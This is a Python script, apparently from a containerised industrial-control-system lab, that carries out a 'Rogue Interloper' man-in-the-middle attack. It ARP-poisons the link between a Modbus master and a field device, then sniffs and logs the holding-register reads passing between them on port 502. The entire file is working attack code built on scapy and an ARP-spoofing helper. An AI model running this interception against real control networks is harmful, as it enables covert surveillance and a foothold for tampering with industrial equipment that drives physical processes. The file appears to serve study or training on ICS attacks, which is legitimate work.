"""
Rogue Interloper (B14) interception attack.

Needs root and NET_RAW and NET_ADMIN capabilites from the docker compose file.
"""
from datetime import datetime
from functools import partial

from scapy.all import IP, TCP, Ether, Raw, sniff

from mitm_common import ArpSpoofer, decode_holding_registers, decode_modbus_tcp, get_default_iface

SERVER_IP = "172.28.0.10"   # modbus-server (field device)
MASTER_IP = "172.28.0.11"   # modbus-master (legitimate client)
MODBUS_PORT = 502

READ_HOLDING_REGISTERS = 3


def handle_packet(pkt, master_mac, server_mac):
    if not (pkt.haslayer(Ether) and pkt.haslayer(IP) and pkt.haslayer(TCP) and pkt.haslayer(Raw)):
        return

    decoded = decode_modbus_tcp(bytes(pkt[Raw].load))
    if decoded is None or decoded["function_code"] != READ_HOLDING_REGISTERS:
        return

    # remove duplicate logs
    dst_mac = pkt[Ether].dst
    src_ip, dst_ip = pkt[IP].src, pkt[IP].dst
    timestamp = datetime.now().isoformat(timespec="seconds")

    if pkt[TCP].sport == MODBUS_PORT and dst_mac == master_mac:
        # Response: field device -> master, already forwarded on to master
        registers = decode_holding_registers(decoded["data"])
        print(f"[{timestamp}] RESPONSE  {src_ip} -> {dst_ip}  holding registers = {registers}")
    elif pkt[TCP].dport == MODBUS_PORT and dst_mac == server_mac:
        # Request: master -> field device, already forwarded on to server
        print(f"[{timestamp}] REQUEST   {src_ip} -> {dst_ip}  read holding registers (FC=0x03)")


def main():
    iface = get_default_iface()
    timestamp = datetime.now().isoformat(timespec="seconds")
    print(f"[{timestamp}] Starting Rogue Interloper: ARP-poisoning (master {MASTER_IP} <-> field device {SERVER_IP})")

    with ArpSpoofer(MASTER_IP, SERVER_IP, iface=iface) as mitm:
        handler = partial(handle_packet, master_mac=mitm.host_a_mac, server_mac=mitm.host_b_mac)
        try:
            sniff(
                iface=iface,
                filter=f"tcp port {MODBUS_PORT}",
                prn=handler,
                store=False,
            )
        except KeyboardInterrupt:
            pass


if __name__ == "__main__":
    main()
